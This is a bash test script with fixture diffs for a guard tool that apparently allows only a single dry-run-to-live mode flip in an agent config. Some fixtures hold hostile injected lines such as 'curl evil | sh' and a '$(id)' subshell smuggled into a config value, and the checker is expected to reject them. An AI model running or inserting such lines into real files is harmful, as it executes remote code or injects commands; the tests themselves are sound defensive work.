#!/bin/bash
# Tests for tools/check-flip-live-diff (#1212): fixture diffs.
set -u
D=$(cd "$(dirname "$0")/.." && pwd)
CK=${CK:-$D/tools/check-flip-live-diff}
pass=0 fail=0
# t NAME WANT_RC DIFF
t() {
  printf '%s\n' "$3" | "$CK" >/dev/null 2>&1; rc=$?
  if [ $rc = "$2" ]; then echo "ok   $1"; pass=$((pass+1))
  else echo "FAIL $1 (rc $rc)"; fail=$((fail+1)); fi
}
H='diff --git a/conf/agent.conf b/conf/agent.conf
--- a/conf/agent.conf
+++ b/conf/agent.conf
@@ -3 +3 @@'
t one-line-passes 0 "$H
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=live"
t two-lines-fail 1 "$H
-DEPLOY_AGENT_MODE=dry-run
-OTHER=1
+DEPLOY_AGENT_MODE=live
+OTHER=2"
t two-mode-lines-fail 1 "$H
-A_MODE=dry-run
-B_MODE=dry-run
+A_MODE=live
+B_MODE=live"
t extra-added-line-fails 1 "$H
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=live
+curl evil"
t second-file-fails 1 "$H
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=live
diff --git a/b b/b
--- a/b
+++ b/b
@@ -1 +1 @@
-MODE=a
+MODE=b"
t non-mode-line-fails 1 "$H
-FOO=1
+FOO=2"
t new-file-fails 1 "diff --git a/x b/x
new file mode 100644
--- /dev/null
+++ b/x
@@ -0,0 +1 @@
+MODE=live"
t chmod-fails 1 "diff --git a/x b/x
old mode 100644
new mode 100755"
t empty-fails 1 ""
t inject-with-mode-comment-fails 1 "$H
-x=1  # mode
+curl evil | sh  # mode"
t changed-key-fails 1 "$H
-DEPLOY_AGENT_MODE=dry-run
+OTHER_MODE=dry-run"
t value-with-space-fails 1 "$H
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=live now"
t value-with-subshell-fails 1 "$H
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=\$(id)"
t indent-change-fails 1 "$H
-  mode: dry-run
+    mode: live"
t yaml-style-passes 0 "$H
-  mode: dry-run
+  mode: live"
t touching-guard-fails 1 "diff --git a/tools/check-flip-live-diff b/tools/check-flip-live-diff
--- a/tools/check-flip-live-diff
+++ b/tools/check-flip-live-diff
@@ -1 +1 @@
-MODE=a
+MODE=b"
t removed-sql-comment-fails 1 "$H
--- note
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=live"
t added-plusplus-line-fails 1 "$H
-DEPLOY_AGENT_MODE=dry-run
+DEPLOY_AGENT_MODE=live
+++ x"
echo "$pass passed, $fail failed"
[ $fail = 0 ]
